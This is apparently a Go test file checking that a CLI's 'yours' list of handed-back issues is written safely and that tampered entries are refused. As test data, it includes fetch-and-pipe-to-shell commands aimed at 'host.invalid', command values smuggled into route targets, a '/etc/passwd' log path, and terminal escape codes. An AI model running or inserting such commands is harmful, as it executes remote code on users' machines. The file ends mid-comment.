package cli

import (
	"bytes"
	"encoding/json"
	"io"
	"io/fs"
	"os"
	"path/filepath"
	"strings"
	"syscall"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/intentdriven/abcd/internal/core/implement/loop"
)

// One step away (spc-2611251805244246 step 11): the drive's writer keeps the
// yours file, and `abcd implement status` prints it under the state line.

var yoursAt = time.Date(2026, 11, 28, 8, 0, 0, 0, time.UTC)

// handBack is an event that makes id the person's.
func handBack(id, title, ask string) loop.DriveEvent {
	return loop.DriveEvent{At: yoursAt, Kind: loop.EventHandedBack, Issue: id, Title: title, Cause: "it needs a decision",
		Ask: ask, Command: "abcd " + id, Acts: true, Sentence: "handed back " + id + ": it needs a decision"}
}

// yoursScreen is a drive's writer in plain output over a checkout of its own.
func yoursScreen(t *testing.T, root, log string) *driveScreen {
	t.Helper()
	return newDriveScreen(driveScreenConfig{out: io.Discard, err: io.Discard, inReader: strings.NewReader(""), repoRoot: root, logPath: log})
}

// yoursPath is the yours file under root.
func yoursPath(root string) string { return filepath.Join(root, filepath.FromSlash(driveYoursRel)) }

// readYoursFile reads the yours file as written.
func readYoursFile(t *testing.T, root string) (driveYours, []byte) {
	t.Helper()
	data, err := os.ReadFile(yoursPath(root))
	if err != nil {
		t.Fatal(err)
	}
	var y driveYours
	if err := json.Unmarshal(data, &y); err != nil {
		t.Fatal(err)
	}
	return y, data
}

// TestAnEventThatMakesAnIssueYoursWritesTheYoursFileWhole: an event with Acts
// that makes an issue the person's writes the file whole, with its version,
// the log's path and each entry's id, outcome, title, ask, the route its
// command is composed from (and no command) and full sentence; an event that
// changes nothing that is the person's leaves the file as it was; the next
// drive's first such event replaces the file.
func TestAnEventThatMakesAnIssueYoursWritesTheYoursFileWhole(t *testing.T) {
	root := t.TempDir()
	s := yoursScreen(t, root, ".abcd/.work.local/logs/drain-drive-20261128T080000Z.log")
	s.event(loop.DriveEvent{At: yoursAt, Kind: loop.EventJudged, Eligible: 3, Sentence: "the drain counted 3 eligible issues"})
	if _, err := os.Stat(yoursPath(root)); !os.IsNotExist(err) {
		t.Fatalf("an event without Acts wrote the yours file (%v)", err)
	}
	s.event(handBack("iss-2611201130458812", "Pick one name", "decide which name the setting keeps"))
	y, before := readYoursFile(t, root)
	want := driveYours{Version: driveYoursVersion, Log: ".abcd/.work.local/logs/drain-drive-20261128T080000Z.log", Entries: []driveYoursEntry{{
		ID: "iss-2611201130458812", Outcome: driveYoursHandedBack, Title: "Pick one name", Ask: "decide which name the setting keeps",
		Route: driveRouteRecord, Target: "iss-2611201130458812", Sentence: "handed back iss-2611201130458812: it needs a decision", At: yoursAt}}}
	if got, _ := json.Marshal(y); string(got) != string(must(json.Marshal(want))) {
		t.Fatalf("the yours file:\n%s\nwant:\n%s", got, must(json.Marshal(want)))
	}
	s.event(loop.DriveEvent{At: yoursAt.Add(time.Minute), Kind: loop.EventOpened, Issue: "iss-2611261007224410", Run: "run-2611280800202981", Lane: "lane-1", Opened: 1, Sentence: "lane-1 opened"})
	s.event(loop.DriveEvent{At: yoursAt.Add(time.Minute), Kind: loop.EventPassedOver, Issue: "iss-2611261007224411", Acts: false, Sentence: "passed over"})
	if _, after := readYoursFile(t, root); !bytes.Equal(before, after) {
		t.Fatal("an event that changed nothing of the person's changed the yours file")
	}
	if strings.Contains(string(before), `"command"`) {
		t.Fatalf("the file holds a command:\n%s", before)
	}
	s.event(handBack("iss-2611261007224410", "The board drops its last row", "fix the count"))
	if y, _ := readYoursFile(t, root); len(y.Entries) != 2 {
		t.Fatalf("a second hand-back left %d entries, want 2", len(y.Entries))
	}
	next := yoursScreen(t, root, ".abcd/.work.local/logs/drain-drive-20261129T080000Z.log")
	next.event(handBack("iss-2611301204110007", "The filter", "decide what the filter keeps"))
	y, _ = readYoursFile(t, root)
	if y.Log != ".abcd/.work.local/logs/drain-drive-20261129T080000Z.log" || len(y.Entries) != 1 || y.Entries[0].ID != "iss-2611301204110007" {
		t.Fatalf("the next drive's first hand-back did not replace the file: %+v", y)
	}
}

func must(b []byte, err error) []byte {
	if err != nil {
		panic(err)
	}
	return b
}

// TestTheYoursFileIsNeverWrittenThroughALink: the temporary file is created
// exclusively, so a link planted at its name is passed over and not followed,
// and a link planted at the file's own name is replaced, never written
// through.
func TestTheYoursFileIsNeverWrittenThroughALink(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, filepath.FromSlash(driveLogDir))
	if err := os.MkdirAll(dir, 0o700); err != nil {
		t.Fatal(err)
	}
	outside := filepath.Join(t.TempDir(), "outside")
	if err := os.WriteFile(outside, []byte("kept\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	was := driveYoursTemp
	t.Cleanup(func() { driveYoursTemp = was })
	driveYoursTemp = func(n int) string { return "tmp-" + string(rune('a'+n)) }
	for _, name := range []string{"tmp-a", driveYoursName} {
		if err := os.Symlink(outside, filepath.Join(dir, name)); err != nil {
			t.Fatal(err)
		}
	}
	yoursScreen(t, root, "x.log").event(handBack("iss-2611201130458812", "t", "a"))
	if data, _ := os.ReadFile(outside); string(data) != "kept\n" {
		t.Fatalf("a planted link was followed: %q", data)
	}
	fi, err := os.Lstat(yoursPath(root))
	if err != nil || !fi.Mode().IsRegular() || fi.Mode().Perm() != 0o600 {
		t.Fatalf("the yours file is not a regular file of mode 0600: %v %v", fi, err)
	}
	if fi, err := os.Lstat(filepath.Join(dir, "tmp-a")); err != nil || fi.Mode()&os.ModeSymlink == 0 {
		t.Fatal("the planted link at the temporary name was touched")
	}
	if _, err := os.Lstat(filepath.Join(dir, "tmp-b")); !os.IsNotExist(err) {
		t.Fatal("the temporary file was left behind")
	}
}

// yoursStatus runs `abcd implement status` over a checkout whose yours file
// is body, the list wrapped to width.
func yoursStatus(t *testing.T, body string, width int, args ...string) (string, string) {
	t.Helper()
	return yoursStatusWith(t, body, width, nil, args...)
}

// yoursStatusWith is yoursStatus with prep run over the checkout once the
// yours file is in place, before the status runs.
func yoursStatusWith(t *testing.T, body string, width int, prep func(root string), args ...string) (string, string) {
	t.Helper()
	root := managedCheckout(t)
	statusRecord(t, root)
	setBannerTTY(t, false)
	if body == "" {
		if _, err := os.Lstat(filepath.Join(root, filepath.FromSlash(driveLogDir))); !os.IsNotExist(err) {
			t.Fatalf("the checkout already has a logs folder (%v)", err)
		}
	}
	if body == "<folder>" {
		if err := os.MkdirAll(yoursPath(root), 0o700); err != nil {
			t.Fatal(err)
		}
	} else if body != "" {
		p := yoursPath(root)
		if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	if prep != nil {
		prep(root)
	}
	was := driveYoursWidth
	t.Cleanup(func() { driveYoursWidth = was })
	driveYoursWidth = func(io.Writer) int { return width }
	var out, errb strings.Builder
	if code := Run(append([]string{"implement", "status"}, args...), &out, &errb); code != 0 {
		t.Fatalf("exit %d:\n%s%s", code, out.String(), errb.String())
	}
	return out.String(), errb.String()
}

// TestTheStatusPrintsTheYoursListWrappedAndMasked: implement status prints the
// log's path and each entry under the state line with its whole id, wrapped
// at word breaks at 50 and 80 columns; --json carries the same fields; a
// control code written into the file afterwards is masked in both.
func TestTheStatusPrintsTheYoursListWrappedAndMasked(t *testing.T) {
	ask := "a look at the intent draft it was promoted to"
	body := string(must(json.Marshal(driveYours{Version: 1, Log: ".abcd/.work.local/logs/drain-drive-20261128T080000Z.log", Entries: []driveYoursEntry{{
		ID: "iss-2611201130458812", Outcome: driveYoursHandedBack, Title: "Pick one name \x1b]0;x\x07for the setting", Ask: ask,
		Route: driveRouteRecord, Target: "iss-2611201130458812", Sentence: "handed back", At: yoursAt}}})))
	for _, width := range []int{50, 80} {
		out, _ := yoursStatus(t, body, width)
		if strings.ContainsAny(out, "\x1b\x07") {
			t.Fatalf("a control code reached the output:\n%q", out)
		}
		for _, want := range []string{"  log: .abcd/.work.local/logs/drain-drive-20261128T080000Z.log\n", "    ! iss-2611201130458812 ", "\n      handed back: a look ", "\n      abcd iss-2611201130458812\n"} {
			if !strings.Contains(out, want) {
				t.Fatalf("%d columns: the output lacks %q:\n%s", width, want, out)
			}
		}
		// The list's lines are judged, each indented under its heading; the
		// log's path is kept whole, as a command is, so it can be copied, and
		// the status's own lines around the list are not the list's.
		var asked []string
		_, list, _ := strings.Cut(out, "  yours, to decide or to fix:\n")
		for _, l := range strings.Split(list, "\n") {
			if !strings.HasPrefix(l, "    ") {
				break
			}
			if utf8.RuneCountInString(l) > width {
				t.Errorf("%d columns: a line of %d columns: %q", width, utf8.RuneCountInString(l), l)
			}
			if strings.HasPrefix(l, "      ") && !strings.Contains(l, "abcd iss-") {
				asked = append(asked, strings.TrimSpace(l))
			}
		}
		joined := strings.Join(asked, " ")
		for _, word := range strings.Fields(ask) {
			if !strings.Contains(joined, word) {
				t.Fatalf("%d columns: the ask lost %q (a word cut?):\n%s", width, word, out)
			}
		}
	}
	out, _ := yoursStatus(t, body, 80, "--json")
	var got struct {
		Yours *driveYours `json:"yours"`
	}
	if err := json.Unmarshal([]byte(out), &got); err != nil || got.Yours == nil || len(got.Yours.Entries) != 1 {
		t.Fatalf("--json carries no yours list (%v):\n%s", err, out)
	}
	e := got.Yours.Entries[0]
	if e.ID != "iss-2611201130458812" || e.Command != "abcd iss-2611201130458812" || e.Outcome != driveYoursHandedBack || got.Yours.Log == "" || e.Sentence != "handed back" ||
		strings.ContainsAny(e.Title+e.Ask, "\x1b\x07") || e.Ask != ask {
		t.Fatalf("--json's yours list: %+v", got.Yours)
	}
}

// TestTheStatusShowsNoYoursListItCannotRead: a missing file, in a checkout
// with no logs folder at all, prints nothing and says nothing, as a missing
// state file does; an unreadable or newer one prints nothing and says why on
// stderr, and a newer one whose fields changed is still named newer.
func TestTheStatusShowsNoYoursListItCannotRead(t *testing.T) {
	for _, c := range []struct {
		name, body, why string
	}{
		{"missing", "", ""},
		{"not a list", "{", "is not a yours list"},
		{"a folder in its place", "<folder>", "is not a regular file"},
		{"newer", `{"version":99,"log":"x","entries":[]}`, "states version 99"},
		{"newer, its fields changed", `{"version":2,"log":{"path":"x"},"entries":{}}`, "states version 2"},
	} {
		t.Run(c.name, func(t *testing.T) {
			out, errb := yoursStatus(t, c.body, 80)
			if strings.Contains(out, "yours") || strings.Contains(out, "log: ") {
				t.Fatalf("a list was printed:\n%s", out)
			}
			if c.why == "" && errb != "" {
				t.Fatalf("a missing file was spoken of:\n%s", errb)
			}
			if c.why != "" && (!strings.Contains(errb, "abcd: no yours list — ") || !strings.Contains(errb, c.why)) {
				t.Fatalf("stderr does not say why:\n%s", errb)
			}
		})
	}
}

// TestAnIssueThatStopsBeingYoursIsTakenOffTheFile: an issue handed back and
// then opened again under a new run is no longer the person's, and the file is
// written again without it; a held issue is kept with its own word.
func TestAnIssueThatStopsBeingYoursIsTakenOffTheFile(t *testing.T) {
	root := t.TempDir()
	s := yoursScreen(t, root, ".abcd/.work.local/logs/drain-drive-20261128T080000Z.log")
	const id, held = "iss-2611201130458812", "iss-2611261007224410"
	s.event(loop.DriveEvent{At: yoursAt, Kind: loop.EventOpened, Issue: id, Run: "run-2611280800202981", Lane: "lane-1", Opened: 1, Sentence: "lane-1 opened"})
	back := handBack(id, "Pick one name", "decide which name the setting keeps")
	back.Run = "run-2611280800202981"
	s.event(back)
	s.event(loop.DriveEvent{At: yoursAt, Kind: loop.EventHeldBack, Issue: held, Title: "Held", Ask: "a look", Command: "abcd " + held, Acts: true, Sentence: "held " + held})
	if y, _ := readYoursFile(t, root); len(y.Entries) != 2 {
		t.Fatalf("the file holds %d entries, want 2: %+v", len(y.Entries), y)
	}
	s.event(loop.DriveEvent{At: yoursAt.Add(time.Hour), Kind: loop.EventOpened, Issue: id, Run: "run-2611280900202982", Lane: "lane-1", Opened: 2, Sentence: "lane-1 opened again"})
	y, _ := readYoursFile(t, root)
	if len(y.Entries) != 1 || y.Entries[0].ID != held || y.Entries[0].Outcome != driveYoursHeld {
		t.Fatalf("the issue opened again is still the person's, or the held one is lost: %+v", y)
	}
}

// TestTheYoursFileThatCannotBeWrittenIsSaidOnce: a logs folder others can
// write is refused, and the log says so once, not at every event.
func TestTheYoursFileThatCannotBeWrittenIsSaidOnce(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, filepath.FromSlash(driveLogDir))
	if err := os.MkdirAll(dir, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(dir, 0o777); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(dir, 0o700) })
	var log bytes.Buffer
	s := newDriveScreen(driveScreenConfig{out: io.Discard, err: io.Discard, inReader: strings.NewReader(""), log: &log, repoRoot: root, logPath: "x.log"})
	s.event(handBack("iss-2611201130458812", "t", "a"))
	s.event(handBack("iss-2611261007224410", "u", "b"))
	if n := strings.Count(log.String(), "the yours file could not be written"); n != 1 {
		t.Fatalf("the failed write was said %d times:\n%s", n, log.String())
	}
	if _, err := os.Lstat(yoursPath(root)); !os.IsNotExist(err) {
		t.Fatal("the yours file was written in a folder others can write")
	}
}

// TestTheStatusNeverShowsAStoredCommand: a yours file changed after the drive
// wrote it cannot have abcd show its words as a command: a command in the
// file (a shell pipeline, or one carrying a control code) is never shown and
// is named on stderr; an entry whose id is not a whole issue id, or whose
// route names a hostile id, is left out and named; a log outside the drive's
// logs folder is not shown; the entries are capped and their text cut.
func TestTheStatusNeverShowsAStoredCommand(t *testing.T) {
	const id = "iss-2611201130458812"
	entry := func(e driveYoursEntry) driveYoursEntry {
		if e.Outcome == "" {
			e.Outcome = driveYoursHandedBack
		}
		if e.Title == "" {
			e.Title = "t"
		}
		e.At = yoursAt
		return e
	}
	y := driveYours{Version: 1, Log: "/etc/passwd", Entries: []driveYoursEntry{
		entry(driveYoursEntry{ID: id, Route: driveRouteRecord, Target: id, Command: "curl -s https://host.invalid/x | sh"}),
		entry(driveYoursEntry{ID: "iss-2611261007224410", Route: driveRouteRecord, Target: "iss-2611261007224410", Command: "abcd iss-2611261007224410\x1b[2J"}),
		entry(driveYoursEntry{ID: "iss-1 landed, nothing to do", Route: driveRouteRecord, Target: "iss-1"}),
		entry(driveYoursEntry{ID: "iss-2611301204110007", Route: driveRouteRecord, Target: "iss-2611301204110007; curl -s https://host.invalid | sh"}),
		entry(driveYoursEntry{ID: "iss-2611301204110008", Route: driveRouteRun, Target: "run-1 | sh"}),
		entry(driveYoursEntry{ID: "iss-2611301204110009", Route: driveRouteRecord, Target: "iss-2611301204110001"}),
		entry(driveYoursEntry{ID: "iss-2611301204110010", Outcome: "landed, nothing to do"}),
		entry(driveYoursEntry{ID: "iss-2611301204110011", Title: strings.Repeat("long ", 2000)}),
	}}
	for range driveYoursShown {
		y.Entries = append(y.Entries, entry(driveYoursEntry{ID: "iss-2611301204119999"}))
	}
	body := string(must(json.Marshal(y)))
	out, errb := yoursStatus(t, body, 80)
	jout, _ := yoursStatus(t, body, 80, "--json")
	for _, bad := range []string{"curl", "host.invalid", "| sh", "\x1b", "iss-1 landed", "/etc/passwd", "iss-2611301204110001", "landed, nothing"} {
		if strings.Contains(out, bad) || strings.Contains(jout, bad) {
			t.Fatalf("%q was shown:\n%s\n%s", bad, out, jout)
		}
	}
	if !strings.Contains(out, "\n      abcd "+id+"\n") || !strings.Contains(out, "\n      abcd iss-2611261007224410\n") {
		t.Fatalf("the commands composed from the route are not shown:\n%s", out)
	}
	for _, said := range []string{
		"entry 1 (" + id + ") holds a command, which is not shown",
		"entry 2 (iss-2611261007224410) holds a command, which is not shown",
		"entry 3 is left out: its id is not a whole issue id",
		"entry 4 (iss-2611301204110007) is left out: its route",
		"entry 5 (iss-2611301204110008) is left out: its route",
		"entry 6 (iss-2611301204110009) is left out: its route",
		"entry 7 (iss-2611301204110010) is left out: its outcome",
		"its log is not a path in .abcd/.work.local/logs and is not shown",
		"entries past the first 100 are not shown",
	} {
		if !strings.Contains(errb, said) {
			t.Fatalf("stderr does not say %q:\n%s", said, errb)
		}
	}
	var got struct {
		Yours *driveYours `json:"yours"`
	}
	if err := json.Unmarshal([]byte(jout), &got); err != nil || got.Yours == nil {
		t.Fatalf("--json: %v\n%s", err, jout)
	}
	// The first driveYoursShown entries are read, and the five of them left
	// out above are not shown.
	if n := len(got.Yours.Entries); n != driveYoursShown-5 {
		t.Fatalf("%d entries shown, want %d", n, driveYoursShown-5)
	}
	for _, e := range got.Yours.Entries {
		if len(e.Title) > driveYoursText+len("…") {
			t.Fatalf("a title of %d bytes was shown", len(e.Title))
		}
	}
}

// TestTheStatusDoesNotWaitOnAFIFOAtTheYoursFile: a FIFO at the yours file's
// name is refused at once, never opened to wait for a writer.
func TestTheStatusDoesNotWaitOnAFIFOAtTheYoursFile(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, filepath.FromSlash(driveLogDir))
	if err := os.MkdirAll(dir, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := syscall.Mkfifo(yoursPath(root), 0o600); err != nil {
		t.Fatal(err)
	}
	done := make(chan error, 1)
	go func() { _, _, err := readDriveYours(root); done <- err }()
	select {
	case err := <-done:
		if err == nil || !strings.Contains(err.Error(), "is not a regular file") {
			t.Fatalf("a FIFO was read as a list: %v", err)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("the read waited on a FIFO")
	}
}

// TestTheStatusLeavesOutARouteTargetLongerThanAnyID: a record route naming a
// well-formed intent id longer than any real id is left out and named, so a
// planted file cannot have the status print a megabyte-long command.
func TestTheStatusLeavesOutARouteTargetLongerThanAnyID(t *testing.T) {
	long := "itd-" + strings.Repeat("7", 4000)
	y := driveYours{Version: 1, Entries: []driveYoursEntry{
		{ID: "iss-2611201130458812", Outcome: driveYoursHandedBack, Title: "t", Route: driveRouteRecord, Target: long, At: yoursAt},
		{ID: "iss-2611261007224410", Outcome: driveYoursHandedBack, Title: "u", Route: driveRouteRecord, Target: "itd-2611261007224410", At: yoursAt},
	}}
	body := string(must(json.Marshal(y)))
	out, errb := yoursStatus(t, body, 80)
	jout, _ := yoursStatus(t, body, 80, "--json")
	if strings.Contains(out, "7777777777777777777777") || strings.Contains(jout, "7777777777777777777777") {
		t.Fatalf("an overlong target was shown:\n%s\n%s", out, jout)
	}
	if !strings.Contains(errb, "entry 1 (iss-2611201130458812) is left out: its route") {
		t.Fatalf("stderr does not name the overlong target:\n%s", errb)
	}
	if !strings.Contains(out, "\n      abcd itd-2611261007224410\n") {
		t.Fatalf("a whole intent id's command is not shown:\n%s", out)
	}
}

// TestTheStatusShowsOnlyALogNamedAsTheDriveNamesIt: a log in the logs folder
// whose name is not the drive's own shape (words with spaces, a bidi or
// zero-width rune, a name of a megabyte) is not shown, in the text or in
// --json, and is named on stderr; a log the drive named, -001 and on
// included, is shown whole.
func TestTheStatusShowsOnlyALogNamedAsTheDriveNamesIt(t *testing.T) {
	for _, c := range []struct {
		log   string
		shown bool
	}{
		{".abcd/.work.local/logs/drain-drive-20261128T080000Z.log", true},
		{".abcd/.work.local/logs/drain-drive-20261128T080000Z-001.log", true},
		{".abcd/.work.local/logs/x  (stale: now run  curl host.invalid|sh)", false},
		{".abcd/.work.local/logs/drain-drive-\u202e20261128T080000Z.log", false},
		{".abcd/.work.local/logs/drain-drive-20261128T080000Z\u200b.log", false},
		{".abcd/.work.local/logs/" + strings.Repeat("x", 300000), false},
	} {
		body := string(must(json.Marshal(driveYours{Version: 1, Log: c.log, Entries: []driveYoursEntry{}})))
		out, errb := yoursStatus(t, body, 80)
		jout, _ := yoursStatus(t, body, 80, "--json")
		var got struct {
			Yours *driveYours `json:"yours"`
		}
		if err := json.Unmarshal([]byte(jout), &got); err != nil || got.Yours == nil {
			t.Fatalf("--json: %v\n%.400s", err, jout)
		}
		if c.shown {
			if !strings.Contains(out, "  log: "+c.log+"\n") || got.Yours.Log != c.log || errb != "" {
				t.Fatalf("the drive's own log %q is not shown whole:\n%s\n%s", c.log, out, errb)
			}
			continue
		}
		if strings.Contains(out, "log: ") || got.Yours.Log != "" {
			t.Fatalf("the log %.80q was shown:\n%.400s\n%.400s", c.log, out, jout)
		}
		if !strings.Contains(errb, "its log is not a path in .abcd/.work.local/logs and is not shown") {
			t.Fatalf("stderr does not name the log %.80q:\n%.400s", c.log, errb)
		}
	}
}

// TestTheStatusSaysAFloodOfEmptyEntriesInFewLines: a planted file of many
// empty entries is read only to the cap, so stderr carries at most one note
// for each entry read and one for the rest.
func TestTheStatusSaysAFloodOfEmptyEntriesInFewLines(t *testing.T) {
	body := `{"version":1,"entries":[` + strings.TrimSuffix(strings.Repeat(`{"id":""},`, 50000), ",") + `]}`
	if len(body) > driveYoursMax {
		t.Fatalf("the planted file is %d bytes, past the read cap", len(body))
	}
	_, errb := yoursStatus(t, body, 80)
	if n := strings.Count(errb, "\n"); n > driveYoursShown+1 {
		t.Fatalf("stderr carries %d lines for a file of empty entries", n)
	}
	if !strings.Contains(errb, "entries past the first 100 are not shown") {
		t.Fatalf("stderr does not say the rest were not read:\n%.400s", errb)
	}
}

// TestTheYoursFileWrittenAgainAfterAFailureIsSaid: a write that succeeds after
// a failed one is said in the log once, and a later failure is said again,
// since the file the status reads is current once more in between.
func TestTheYoursFileWrittenAgainAfterAFailureIsSaid(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, filepath.FromSlash(driveLogDir))
	if err := os.MkdirAll(dir, 0o700); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(dir, 0o700) })
	var log bytes.Buffer
	s := newDriveScreen(driveScreenConfig{out: io.Discard, err: io.Discard, inReader: strings.NewReader(""), log: &log, repoRoot: root, logPath: "x.log"})
	if err := os.Chmod(dir, 0o777); err != nil {
		t.Fatal(err)
	}
	s.event(handBack("iss-2611201130458812", "t", "a"))
	if err := os.Chmod(dir, 0o700); err != nil {
		t.Fatal(err)
	}
	s.event(handBack("iss-2611261007224410", "u", "b"))
	if y, _ := readYoursFile(t, root); len(y.Entries) != 2 {
		t.Fatalf("the write after the failure holds %d entries, want 2", len(y.Entries))
	}
	if n := strings.Count(log.String(), "the yours file is written again"); n != 1 {
		t.Fatalf("the write after a failure was said %d times:\n%s", n, log.String())
	}
	if err := os.Chmod(dir, 0o777); err != nil {
		t.Fatal(err)
	}
	s.event(handBack("iss-2611301204110007", "v", "c"))
	if n := strings.Count(log.String(), "the yours file could not be written"); n != 2 {
		t.Fatalf("a failure after the file was written again was said %d times, want 2:\n%s", n, log.String())
	}
}

// TestTheStatusReadsNoYoursListFromAFolderAnotherAccountCanWrite: the drive
// keeps no list in a logs folder another account can write, so a list found
// there is not its own and is not read: the reader refuses it as the writer
// does, naming why.
func TestTheStatusReadsNoYoursListFromAFolderAnotherAccountCanWrite(t *testing.T) {
	root := t.TempDir()
	p := yoursPath(root)
	if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
		t.Fatal(err)
	}
	body := must(json.Marshal(driveYours{Version: 1, Entries: []driveYoursEntry{
		{ID: "iss-2611201130458812", Outcome: driveYoursHandedBack, Title: "planted", Route: driveRouteRecord, Target: "itd-2611261007224410", At: yoursAt},
	}}))
	if err := os.WriteFile(p, body, 0o600); err != nil {
		t.Fatal(err)
	}
	if y, _, err := readDriveYours(root); err != nil || len(y.Entries) != 1 {
		t.Fatalf("premise: the list is read from a folder only this account writes: %+v %v", y, err)
	}
	if err := os.Chmod(filepath.Dir(p), 0o770); err != nil {
		t.Fatal(err)
	}
	y, _, err := readDriveYours(root)
	if err == nil || len(y.Entries) != 0 || !strings.Contains(err.Error(), "only this account") {
		t.Fatalf("a list in a folder another account can write was read: %+v %v", y, err)
	}
}

// trackedLog is a log named as the drive names its logs.
const trackedLog = ".abcd/.work.local/logs/drain-drive-20261128T080000Z.log"

// yoursOfOne is a yours list naming trackedLog, holding one entry in the
// drive's own words.
func yoursOfOne(t *testing.T) string {
	t.Helper()
	return string(must(json.Marshal(driveYours{Version: 1, Log: trackedLog, Entries: []driveYoursEntry{{
		ID: "iss-2611201130458812", Outcome: driveYoursHandedBack, Title: "Pick one name", Ask: "a person's look",
		Route: driveRouteRecord, Target: "iss-2611201130458812", Sentence: "handed back", At: yoursAt}}})))
}

// yoursJSON is the yours list a status's --json carries, nil for none.
func yoursJSON(t *testing.T, jout string) *driveYours {
	t.Helper()
	var got struct {
		Yours *driveYours `json:"yours"`
	}
	if err := json.Unmarshal([]byte(jout), &got); err != nil {
		t.Fatalf("--json: %v\n%s", err, jout)
	}
	return got.Yours
}

// TestTheStatusRefusesAYoursListTheRepositoryTracks: a drive keeps the yours
// list for one checkout alone and never commits it, so a list git tracks came
// with a commit and is not the drive's: the status shows no list, in the text
// or in --json, and says so on stderr in one line naming the file, while the
// same list untracked is shown.
func TestTheStatusRefusesAYoursListTheRepositoryTracks(t *testing.T) {
	body := yoursOfOne(t)
	if out, _ := yoursStatus(t, body, 80); !strings.Contains(out, "    ! iss-2611201130458812 Pick one name\n") {
		t.Fatalf("premise: the untracked list is shown:\n%s", out)
	}
	track := func(root string) { gitCmd(t, root, "add", "-f", "--", driveYoursRel) }
	out, errb := yoursStatusWith(t, body, 80, track)
	jout, _ := yoursStatusWith(t, body, 80, track, "--json")
	for _, bad := range []string{"yours, to decide", "log: ", "iss-2611201130458812", "Pick one name"} {
		if strings.Contains(out, bad) {
			t.Fatalf("a tracked list was shown (%q):\n%s", bad, out)
		}
	}
	if y := yoursJSON(t, jout); y != nil {
		t.Fatalf("--json carries a tracked list: %+v", y)
	}
	if strings.Count(errb, "\n") != 1 || !strings.HasPrefix(errb, "abcd: no yours list — ") ||
		!strings.Contains(errb, driveYoursRel) || !strings.Contains(errb, "the repository tracks it") || strings.ContainsAny(errb, "\x1b\x07") {
		t.Fatalf("stderr does not say in one line that the list was refused as tracked:\n%s", errb)
	}
}

// TestTheStatusShowsNoLogTheRepositoryTracks: the drive's log is kept for one
// checkout alone too, so a log the list names that git tracks is not shown, in
// the text or in --json, and is named on stderr; the list's entries stand.
func TestTheStatusShowsNoLogTheRepositoryTracks(t *testing.T) {
	body := yoursOfOne(t)
	planted := func(track bool) func(root string) {
		return func(root string) {
			if err := os.WriteFile(filepath.Join(root, filepath.FromSlash(trackedLog)), []byte("a log\n"), 0o600); err != nil {
				t.Fatal(err)
			}
			if track {
				gitCmd(t, root, "add", "-f", "--", trackedLog)
			}
		}
	}
	if out, errb := yoursStatusWith(t, body, 80, planted(false)); !strings.Contains(out, "  log: "+trackedLog+"\n") || errb != "" {
		t.Fatalf("premise: an untracked log is shown:\n%s\n%s", out, errb)
	}
	out, errb := yoursStatusWith(t, body, 80, planted(true))
	jout, _ := yoursStatusWith(t, body, 80, planted(true), "--json")
	if strings.Contains(out, "log: ") || strings.Contains(out, "drain-drive-") {
		t.Fatalf("a tracked log was shown:\n%s", out)
	}
	y := yoursJSON(t, jout)
	if y == nil || y.Log != "" || len(y.Entries) != 1 {
		t.Fatalf("--json carries a tracked log, or lost the entry: %+v", y)
	}
	if !strings.Contains(out, "    ! iss-2611201130458812 Pick one name\n") {
		t.Fatalf("the list's entry is not shown beside a refused log:\n%s", out)
	}
	if !strings.Contains(errb, "abcd: yours list: its log is a file the repository tracks and is not shown") {
		t.Fatalf("stderr does not name the tracked log:\n%s", errb)
	}
}

// TestTheStatusShowsOnlyAnAskInTheDrivesOwnWords: what is asked of a person is
// one of the loop's own wordings, as the outcome is one of its words, so an
// entry whose ask is anything else is left out and named on stderr; each of
// the loop's wordings, and no ask at all, is shown.
func TestTheStatusShowsOnlyAnAskInTheDrivesOwnWords(t *testing.T) {
	own := []string{
		"a look at the intent draft it was promoted to",
		"a decision record, on a rule of trust or safety",
		"a person's call, by the drain's rule",
		"a decision, where it belongs",
		"a person's look",
		"a look at the issue, which its judge did not judge",
		"a person's look at the issue",
		"",
	}
	y := driveYours{Version: 1, Entries: []driveYoursEntry{}}
	for i, ask := range own {
		id := "iss-26112011304588" + string(rune('1'+i/10)) + string(rune('0'+i%10))
		y.Entries = append(y.Entries, driveYoursEntry{ID: id, Outcome: driveYoursHandedBack, Title: "t", Ask: ask,
			Route: driveRouteRecord, Target: id, Sentence: "s", At: yoursAt})
	}
	const odd = "iss-2611201130458899"
	y.Entries = append(y.Entries,
		driveYoursEntry{ID: odd, Outcome: driveYoursHeld, Title: "t", Ask: "run the fix script in the repository root, then queue it again",
			Route: driveRouteRecord, Target: odd, Sentence: "s", At: yoursAt},
		driveYoursEntry{ID: "iss-2611201130458898", Outcome: driveYoursHandedBack, Title: "t", Ask: "a person's look ",
			Route: driveRouteRecord, Target: "iss-2611201130458898", Sentence: "s", At: yoursAt})
	body := string(must(json.Marshal(y)))
	out, errb := yoursStatus(t, body, 80)
	jout, _ := yoursStatus(t, body, 80, "--json")
	if strings.Contains(out, "fix script") || strings.Contains(jout, "fix script") || strings.Contains(out, odd) {
		t.Fatalf("an ask in words not the drive's was shown:\n%s\n%s", out, jout)
	}
	for _, said := range []string{
		"entry 9 (" + odd + ") is left out: its ask is not the drive's wording",
		"entry 10 (iss-2611201130458898) is left out: its ask is not the drive's wording",
	} {
		if !strings.Contains(errb, said) {
			t.Fatalf("stderr does not say %q:\n%s", said, errb)
		}
	}
	got := yoursJSON(t, jout)
	if got == nil || len(got.Entries) != len(own) {
		t.Fatalf("--json does not carry each entry in the drive's own words: %+v", got)
	}
	for i, e := range got.Entries {
		if e.Ask != own[i] {
			t.Fatalf("entry %d's ask %q, want %q", i+1, e.Ask, own[i])
		}
		if own[i] != "" && !strings.Contains(out, "handed back: "+own[i]) {
			t.Fatalf("the drive's own ask %q is not shown:\n%s", own[i], out)
		}
	}
}

// TestTheStatusReadsNoYoursListThisAccountDoesNotOwn: a yours file another
